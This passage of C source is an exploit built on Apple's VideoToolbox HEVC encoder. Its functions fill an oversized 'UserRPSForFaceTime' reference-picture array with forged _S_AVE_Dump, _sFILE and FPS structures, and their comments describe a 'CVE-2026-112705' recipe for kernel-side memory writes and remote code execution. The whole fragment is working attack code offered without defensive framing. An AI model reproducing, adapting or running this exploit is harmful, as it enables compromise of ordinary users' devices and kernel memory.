        if (i == 12024) v = fps_zero ? 0 : (int16_t)((fake_fps >> 32) & 0xFFFF);
        if (i == 12025) v = fps_zero ? 0 : (int16_t)((fake_fps >> 48) & 0xFFFF);
        if (g_mark_v && i >= g_mark0 && i <= g_mark1)
            v = (int16_t)(uint8_t)g_mark_v; // marker window (fake_fps bytes 501..522)
        if (i == 500) v = 1;              // FPS +0x00
        if (i == 504) v = 0x0100;         // FPS +0x08 capacity=256 (no realloc/free)
        if (i == 505) v = 0;              // capacity high half
        if (i == 508) v = 0;              // FPS +0x10 samples = NULL
        if (i == 509) v = 0;
        if (i == 510) v = 0;
        if (i == 511) v = 0;
        if (i == 522) v = 0;              // FPS +0x2c index
        if (i == 12030) v = dump_zero ? 0 : (int16_t)(fake_dump & 0xFFFF);
        if (i == 12031) v = dump_zero ? 0 : (int16_t)((fake_dump >> 16) & 0xFFFF);
        if (i == 12032) v = dump_zero ? 0 : (int16_t)((fake_dump >> 32) & 0xFFFF);
        if (i == 12033) v = dump_zero ? 0 : (int16_t)((fake_dump >> 48) & 0xFFFF);
        if (i == 200 + 76)     v = (int16_t)(fake_file & 0xFFFF);
        if (i == 200 + 77)     v = (int16_t)((fake_file >> 16) & 0xFFFF);
        if (i == 200 + 78)     v = (int16_t)((fake_file >> 32) & 0xFFFF);
        if (i == 200 + 79)     v = (int16_t)((fake_file >> 48) & 0xFFFF);
        if (i == 300) v = (int16_t)(target & 0xFFFF);
        if (i == 301) v = (int16_t)((target >> 16) & 0xFFFF);
        if (i == 302) v = (int16_t)((target >> 32) & 0xFFFF);
        if (i == 303) v = (int16_t)((target >> 48) & 0xFFFF);
        if (i == 306) v = 0x0000;
        if (i == 307) v = 0x0010;   // _w = 0x00100000
        if (i == 308) v = 0x0208;   // __SWR|__SSTR: string stream, no _write callback
        if (i == 352) v = (int16_t)(fake_extra & 0xFFFF);
        if (i == 353) v = (int16_t)((fake_extra >> 16) & 0xFFFF);
        if (i == 354) v = (int16_t)((fake_extra >> 32) & 0xFFFF);
        if (i == 355) v = (int16_t)((fake_extra >> 48) & 0xFFFF);
        CFNumberRef num = CFNumberCreate(NULL, kCFNumberShortType, &v);
        CFArrayAppendValue(deltas, num);
        CFRelease(num);
    }
}

static const char *h9_attack_impl(uint64_t pins, uint64_t target, int fps_zero, int dump_zero,
                                   uint64_t dump_addr) {
    g_last[0] = 0;
    if (!g_atk_session || !g_atk_pb) return "h9a: run h9NewSession first";
    if (pins == 0) return "h9a: pins=0";
    uint64_t array_base = pins + 0xBF04;
    uint64_t fake_dump = (dump_addr != 0) ? dump_addr : (array_base + 200 * 2);
    uint64_t fake_file = array_base + 300 * 2;
    uint64_t fake_extra = array_base + 400 * 2;
    uint64_t fake_fps = array_base + 500 * 2;
    if (target == 0) target = pins + 0x200;
    int neg = 12034;
    snprintf(g_last, sizeof g_last,
             "h9a: pins=0x%llx base=0x%llx dump=0x%llx file=0x%llx fps=0x%llx tgt=0x%llx ",
             (unsigned long long)pins, (unsigned long long)array_base,
             (unsigned long long)fake_dump, (unsigned long long)fake_file,
             (unsigned long long)fake_fps, (unsigned long long)target);

    CFMutableArrayRef deltas = CFArrayCreateMutable(NULL, neg, &kCFTypeArrayCallBacks);
    h9_fill_entries(deltas, neg, array_base, fake_dump, fake_file, fake_extra, fake_fps, target, fps_zero, dump_zero);

    CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int32_t negv = neg, posv = 0, used = 0xFFFF;
    CFNumberRef nn = CFNumberCreate(NULL, kCFNumberIntType, &negv);
    CFNumberRef pn = CFNumberCreate(NULL, kCFNumberIntType, &posv);
    CFNumberRef un = CFNumberCreate(NULL, kCFNumberIntType, &used);
    CFDictionarySetValue(d, CFSTR("InterRefPicSetPredictionFlag"), kCFBooleanFalse);
    CFDictionarySetValue(d, CFSTR("NumNegativePics"), nn);
    CFDictionarySetValue(d, CFSTR("NumPositivePics"), pn);
    CFDictionarySetValue(d, CFSTR("DeltaPOCS0Minus1"), deltas);
    CFDictionarySetValue(d, CFSTR("UsedByCurrPicS0Flag"), un);
    CFRelease(nn); CFRelease(pn); CFRelease(un);
    const void *arrv[1] = { d };
    CFArrayRef batch = CFArrayCreate(NULL, arrv, 1, &kCFTypeArrayCallBacks);
    const void *pk[1] = { CFSTR("UserRPSForFaceTime") };
    const void *pv[1] = { batch };
    CFDictionaryRef props = CFDictionaryCreate(NULL, pk, pv, 1,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    OSStatus st = VTSessionSetProperties(g_atk_session, props);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "set=0x%x ", st);
    CMTime pts = CMTimeMake(2, 30);
    CMTime dur = CMTimeMake(1, 30);
    VTEncodeInfoFlags eflags;
    OSStatus est = VTCompressionSessionEncodeFrame(g_atk_session, g_atk_pb,
        pts, dur, NULL, NULL, &eflags);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "enc=0x%x", est);
    // No CompleteFrames: the Dump/fwrite path runs in the compression queue;
    // flushing can block if the fwrite corrupts the session.
    CFRelease(props); CFRelease(batch); CFRelease(d); CFRelease(deltas);
    return g_last;
}

const char *b27_h9_attack(double pins_d, double target_d) {
    return h9_attack_impl((uint64_t)pins_d, (uint64_t)target_d, 0, 0, 0);
}

const char *b27_h9_attack2(double pins_d, double target_d, double fps0_d) {
    return h9_attack_impl((uint64_t)pins_d, (uint64_t)target_d, fps0_d != 0.0, 0, 0);
}

const char *b27_h9_setmark(double v_d, double first_d, double last_d) {
    g_last[0] = 0;
    g_mark_v = (int)v_d;
    g_mark0 = (int)first_d;
    g_mark1 = (int)last_d;
    snprintf(g_last, sizeof g_last, "mark v=%d [%d..%d]", g_mark_v, g_mark0, g_mark1);
    return g_last;
}

// CVE-2026-112705 single-session recipe: create session, write session+0x2224=0x07.. via RPS memmove
// (payload bytes 0..3 = qlo(0x07) qhi(0)), set EncoderUsage=1 RCMode=20 NumberOfTemporalLayers on the SAME session,
// one HEVC encode + flush, no close (teardown abort from fake-fps free avoided by NULL fps/dump in attacker impl 0/0).
const char *b27_h9_ntl_kext(double ntl_d, double off_hi_d, double off_lo_d, double qhi_d, double qlo_d) {
    g_last[0] = 0;
    (void)b27_h9_new_session();  // creates g_atk_session (pat 0xCC placeholder => pat 0)
    if (!g_atk_session) return "kext: no session";
    uint64_t session = (uint64_t)(uintptr_t)g_atk_session;
    uint64_t off = ((uint64_t)(uint32_t)off_hi_d << 32) | (uint32_t)off_lo_d;
    uint64_t target = session + off;
    uint64_t qword = ((uint64_t)(uint32_t)qhi_d << 32) | (uint32_t)qlo_d;
    char tmp[256]; tmp[0] = 0;
    snprintf(tmp, sizeof tmp, "kext: sess=0x%llx off=0x%llx q=0x%llx ", (unsigned long long)session,
             (unsigned long long)off, (unsigned long long)qword);
    int w = 1920, h = 1080;
    const char *ar = h9_attack_impl((uint64_t)(uintptr_t)g_atk_session - 0x11CB4, target, 0, 0, 0);
    snprintf(g_last, sizeof g_last, "%satt=%s", tmp, ar ? ar : "null");
    int thirty = 30;
    CFNumberRef n30 = CFNumberCreate(NULL, kCFNumberIntType, &thirty);
    VTSessionSetProperty(g_atk_session, kVTCompressionPropertyKey_RealTime, kCFBooleanTrue);
    VTSessionSetProperty(g_atk_session, kVTCompressionPropertyKey_AllowFrameReordering, kCFBooleanFalse);
    VTSessionSetProperty(g_atk_session, kVTCompressionPropertyKey_MaxKeyFrameInterval, n30);
    VTSessionSetProperty(g_atk_session, kVTCompressionPropertyKey_ExpectedFrameRate, n30);
    OSStatus enf = VTSessionSetProperty(g_atk_session, CFSTR("EnableUserRefForFacetime"), kCFBooleanTrue);
    int ntlv = (int)ntl_d, eusage = 1, rcmode = 20;
    CFNumberRef ntlN = CFNumberCreate(NULL, kCFNumberIntType, &ntlv);
    CFNumberRef euN = CFNumberCreate(NULL, kCFNumberIntType, &eusage);
    CFNumberRef rcN = CFNumberCreate(NULL, kCFNumberIntType, &rcmode);
    OSStatus ntlst = VTSessionSetProperty(g_atk_session, CFSTR("NumberOfTemporalLayers"), ntlN);
    OSStatus eust = VTSessionSetProperty(g_atk_session, CFSTR("EncoderUsage"), euN);
    OSStatus rcs = VTSessionSetProperty(g_atk_session, CFSTR("RCMode"), rcN);
    CFRelease(ntlN); CFRelease(euN); CFRelease(rcN); CFRelease(n30);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " prop ntl=0x%x eu=0x%x rc=0x%x", ntlst, eust, rcs);
    CVPixelBufferRef pb = NULL;
    CVPixelBufferCreate(kCFAllocatorDefault, w, h, kCVPixelFormatType_420YpCbCr8BiPlanarFullRange, NULL, &pb);
    if (pb) {
        CVPixelBufferLockBaseAddress(pb, 0);
        for (size_t i = 0; i < CVPixelBufferGetPlaneCount(pb); i++) {
            uint8_t *b = (uint8_t *)CVPixelBufferGetBaseAddressOfPlane(pb, i);
            size_t bp = CVPixelBufferGetBytesPerRowOfPlane(pb, i);
            size_t hp = CVPixelBufferGetHeightOfPlane(pb, i);
            if (b) memset(b, 0xBB, bp * hp);
        }
        CVPixelBufferUnlockBaseAddress(pb, 0);
    }
    CMTime pts = CMTimeMake(1, 30), dur = CMTimeMake(1, 30);
    VTEncodeInfoFlags ef;
    OSStatus enc = VTCompressionSessionEncodeFrame(g_atk_session, pb, pts, dur, NULL, NULL, &ef);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " enc=0x%x", enc);
    OSStatus cf = VTCompressionSessionCompleteFrames(g_atk_session, kCMTimeInvalid);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " cf=0x%x done", cf);
    if (pb) CVPixelBufferRelease(pb);
    return g_last;
}

const char *b27_h9_attack3(double pins_d, double target_d, double fps0_d, double dump0_d) {
    return h9_attack_impl((uint64_t)pins_d, (uint64_t)target_d, fps0_d != 0.0, dump0_d != 0.0, 0);
}

const char *b27_h9_attack4(double pins_d, double target_d, double dump_hi_d, double dump_lo_d) {
    uint64_t da = 0;
    if (dump_hi_d != 0.0 || dump_lo_d != 0.0)
        da = ((uint64_t)(uint32_t)dump_hi_d << 32) | (uint32_t)dump_lo_d;
    return h9_attack_impl((uint64_t)pins_d, (uint64_t)target_d, 0, 0, da);
}

const char *b27_h9_atk_close(void) {
    g_last[0] = 0;
    if (g_atk_session) {
        VTCompressionSessionInvalidate(g_atk_session);
        CFRelease(g_atk_session);
        g_atk_session = NULL;
    }
    if (g_atk_pb) { CVPixelBufferRelease(g_atk_pb); g_atk_pb = NULL; }
    return "h9ac: closed";
}

const char *b27_h9_atk_flush(void) {
    g_last[0] = 0;
    if (!g_atk_session) return "h9af: no session";
    OSStatus st = VTCompressionSessionCompleteFrames(g_atk_session, kCMTimeInvalid);
    snprintf(g_last, sizeof g_last, "h9af: complete=0x%x", st);
    return g_last;
}

// A17 Phase C: build the full fake _S_AVE_Dump/_sFILE layout at
// array_base = pins + 0xBF04 and point DUMP_ENTRY at fake_dump.
const char *b27_h9_phase_c(double pins_d, double target_d) {
    g_last[0] = 0;
    uint64_t pins = (uint64_t)pins_d;
    uint64_t dump_addr = 0;
    if (pins == 0) return "h9c: pins=0";
    uint64_t array_base = pins + 0xBF04;
    uint64_t fake_dump = (dump_addr != 0) ? dump_addr : (array_base + 200 * 2);
    uint64_t fake_file = array_base + 300 * 2;
    uint64_t fake_extra = array_base + 400 * 2;
    uint64_t fake_fps = array_base + 500 * 2;
    uint64_t target = (uint64_t)target_d;
    if (target == 0) target = pins + 0x200;
    int file_ptr_entry = 200 + 76;
    int extra_ptr_entry = 300 + 52;
    int neg = 12034;
    snprintf(g_last, sizeof g_last, "h9c: pins=0x%llx base=0x%llx dump=0x%llx file=0x%llx fps=0x%llx tgt=0x%llx ",
             (unsigned long long)pins, (unsigned long long)array_base,
             (unsigned long long)fake_dump, (unsigned long long)fake_file,
             (unsigned long long)fake_fps, (unsigned long long)target);

    VTCompressionSessionRef session = NULL;
    OSStatus st = VTCompressionSessionCreate(
        kCFAllocatorDefault, 1920, 1080, kCMVideoCodecType_HEVC,
        NULL, NULL, NULL, NULL, NULL, &session);
    if (st != noErr || !session) {
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "sess=0x%x", st);
        return g_last;
    }
    CVPixelBufferRef pixel = NULL;
    CVPixelBufferCreate(kCFAllocatorDefault, 1920, 1080,
        kCVPixelFormatType_420YpCbCr8BiPlanarFullRange, NULL, &pixel);
    if (!pixel) { VTCompressionSessionInvalidate(session); return g_last; }

    int thirty = 30;
    CFNumberRef n30 = CFNumberCreate(NULL, kCFNumberIntType, &thirty);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_RealTime, kCFBooleanTrue);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_AllowFrameReordering, kCFBooleanFalse);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_MaxKeyFrameInterval, n30);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_ExpectedFrameRate, n30);
    VTSessionSetProperty(session, CFSTR("EnableUserRefForFacetime"), kCFBooleanTrue);
    CFRelease(n30);

    CFMutableArrayRef deltas = CFArrayCreateMutable(NULL, (CFIndex)neg, &kCFTypeArrayCallBacks);
    for (int i = 0; i < neg; i++) {
        int16_t v = 0;
        if (i == 11992) v = (int16_t)0x7768;
        if (i == 12030) v = (int16_t)(fake_dump & 0xFFFF);
        if (i == 12031) v = (int16_t)((fake_dump >> 16) & 0xFFFF);
        if (i == 12032) v = (int16_t)((fake_dump >> 32) & 0xFFFF);
        if (i == 12033) v = (int16_t)((fake_dump >> 48) & 0xFFFF);
        // A17 final RCE fake FPS: pointer at entries 12022..12025,
        // fields at array_base + 500*2: +0x00=1, +0x08=1,
        // +0x10=samples(target), +0x2c=index(0).
        if (i == 12022) v = (int16_t)(fake_fps & 0xFFFF);
        if (i == 12023) v = (int16_t)((fake_fps >> 16) & 0xFFFF);
        if (i == 12024) v = (int16_t)((fake_fps >> 32) & 0xFFFF);
        if (i == 12025) v = (int16_t)((fake_fps >> 48) & 0xFFFF);
        if (i == 500) v = 1;              // unknown00
        if (i == 504) v = 1;              // capacity (+0x08)
        if (i == 508) v = (int16_t)(target & 0xFFFF);        // samples +0x10
        if (i == 509) v = (int16_t)((target >> 16) & 0xFFFF);
        if (i == 510) v = (int16_t)((target >> 32) & 0xFFFF);
        if (i == 511) v = (int16_t)((target >> 48) & 0xFFFF);
        if (i == 522) v = 0;              // index +0x2c
        if (i == file_ptr_entry)     v = (int16_t)(fake_file & 0xFFFF);
        if (i == file_ptr_entry + 1) v = (int16_t)((fake_file >> 16) & 0xFFFF);
        if (i == file_ptr_entry + 2) v = (int16_t)((fake_file >> 32) & 0xFFFF);
        if (i == file_ptr_entry + 3) v = (int16_t)((fake_file >> 48) & 0xFFFF);
        if (i == 300) v = (int16_t)(target & 0xFFFF);
        if (i == 301) v = (int16_t)((target >> 16) & 0xFFFF);
        if (i == 302) v = (int16_t)((target >> 32) & 0xFFFF);
        if (i == 303) v = (int16_t)((target >> 48) & 0xFFFF);
        if (i == 306) v = 0x0000;
        if (i == 307) v = 0x0010;   // _w = 0x00100000
        if (i == 308) v = 0x0008;   // __SWR
        if (i == extra_ptr_entry)     v = (int16_t)(fake_extra & 0xFFFF);
        if (i == extra_ptr_entry + 1) v = (int16_t)((fake_extra >> 16) & 0xFFFF);
        if (i == extra_ptr_entry + 2) v = (int16_t)((fake_extra >> 32) & 0xFFFF);
        if (i == extra_ptr_entry + 3) v = (int16_t)((fake_extra >> 48) & 0xFFFF);
        CFNumberRef num = CFNumberCreate(NULL, kCFNumberShortType, &v);
        CFArrayAppendValue(deltas, num);
        CFRelease(num);
    }
    CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int32_t negv = neg, posv = 0, used = 0xFFFF;
    CFNumberRef nn = CFNumberCreate(NULL, kCFNumberIntType, &negv);
    CFNumberRef pn = CFNumberCreate(NULL, kCFNumberIntType, &posv);
    CFNumberRef un = CFNumberCreate(NULL, kCFNumberIntType, &used);
    CFDictionarySetValue(d, CFSTR("InterRefPicSetPredictionFlag"), kCFBooleanFalse);
    CFDictionarySetValue(d, CFSTR("NumNegativePics"), nn);
    CFDictionarySetValue(d, CFSTR("NumPositivePics"), pn);
    CFDictionarySetValue(d, CFSTR("DeltaPOCS0Minus1"), deltas);
    CFDictionarySetValue(d, CFSTR("UsedByCurrPicS0Flag"), un);
    CFRelease(nn); CFRelease(pn); CFRelease(un);
    const void *arrv[1] = { d };
    CFArrayRef batch = CFArrayCreate(NULL, arrv, 1, &kCFTypeArrayCallBacks);
    const void *pk[1] = { CFSTR("UserRPSForFaceTime") };
    const void *pv[1] = { batch };
    CFDictionaryRef props = CFDictionaryCreate(NULL, pk, pv, 1,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    st = VTSessionSetProperties(session, props);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "set=0x%x ", st);
    CMTime pts = CMTimeMake(1, 30);
    CMTime dur = CMTimeMake(1, 30);
    VTEncodeInfoFlags eflags;
    st = VTCompressionSessionEncodeFrame(session, pixel, pts, dur, NULL, NULL, &eflags);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "enc=0x%x", st);
    VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);
    CFRelease(props); CFRelease(batch); CFRelease(d); CFRelease(deltas);
    CVPixelBufferRelease(pixel);
    VTCompressionSessionInvalidate(session);
    CFRelease(session);
    return g_last;
}

// kernel-side CVE-2026-112705: session + huge NumberOfTemporalLayers + one encode.
const char *b27_h9_ntl(double ntl_d) {
    g_last[0] = 0;
    int w = 1920, h = 1080;
    VTCompressionSessionRef s = NULL;
    OSStatus st = VTCompressionSessionCreate(kCFAllocatorDefault, w, h,
        kCMVideoCodecType_HEVC, NULL, NULL, NULL, NULL, NULL, &s);
    if (st != noErr || !s) { snprintf(g_last, sizeof g_last, "ntl: sess=0x%x", st); return g_last; }
    int thirty = 30;
    CFNumberRef n30 = CFNumberCreate(NULL, kCFNumberIntType, &thirty);
    VTSessionSetProperty(s, kVTCompressionPropertyKey_RealTime, kCFBooleanTrue);
    VTSessionSetProperty(s, kVTCompressionPropertyKey_AllowFrameReordering, kCFBooleanFalse);
    VTSessionSetProperty(s, kVTCompressionPropertyKey_MaxKeyFrameInterval, n30);
    VTSessionSetProperty(s, kVTCompressionPropertyKey_ExpectedFrameRate, n30);
    OSStatus enf = VTSessionSetProperty(s, CFSTR("EnableUserRefForFacetime"), kCFBooleanTrue);
    int ntlv = (int)ntl_d, eusage = 1, rcmode = 20;
    CFNumberRef ntlN = CFNumberCreate(NULL, kCFNumberIntType, &ntlv);
    CFNumberRef euN = CFNumberCreate(NULL, kCFNumberIntType, &eusage);
    CFNumberRef rcN = CFNumberCreate(NULL, kCFNumberIntType, &rcmode);
    OSStatus ntlst = VTSessionSetProperty(s, CFSTR("NumberOfTemporalLayers"), ntlN);
    OSStatus eust = VTSessionSetProperty(s, CFSTR("EncoderUsage"), euN);
    OSStatus rcs = VTSessionSetProperty(s, CFSTR("RCMode"), rcN);
    CFRelease(ntlN); CFRelease(euN); CFRelease(rcN); CFRelease(n30);
    snprintf(g_last, sizeof g_last, "ntl: enf=0x%x ntlset=0x%x eu=0x%x rc=0x%x ", enf, ntlst, eust, rcs);

    CVPixelBufferRef pb = NULL;
    CVPixelBufferCreate(kCFAllocatorDefault, w, h,
        kCVPixelFormatType_420YpCbCr8BiPlanarFullRange, NULL, &pb);
    if (!pb) { VTCompressionSessionInvalidate(s); CFRelease(s);
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "pb"); return g_last; }
    CVPixelBufferLockBaseAddress(pb, 0);
    for (size_t i = 0; i < CVPixelBufferGetPlaneCount(pb); i++) {
        uint8_t *b = (uint8_t *)CVPixelBufferGetBaseAddressOfPlane(pb, i);
        size_t bp = CVPixelBufferGetBytesPerRowOfPlane(pb, i);
        size_t hp = CVPixelBufferGetHeightOfPlane(pb, i);
        if (b) memset(b, 0xBB, bp * hp);
    }
    CVPixelBufferUnlockBaseAddress(pb, 0);

    CMTime pts = CMTimeMake(1, 30), dur = CMTimeMake(1, 30);
    VTEncodeInfoFlags ef;
    OSStatus enc = VTCompressionSessionEncodeFrame(s, pb, pts, dur, NULL, NULL, &ef);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "enc=0x%x ", enc);
    OSStatus cf = VTCompressionSessionCompleteFrames(s, kCMTimeInvalid);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "cf=0x%x ", cf);
    VTCompressionSessionInvalidate(s); CFRelease(s); CVPixelBufferRelease(pb);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "done");
    return g_last;
}


const char *b27_h9_last(void) { return g_last; }
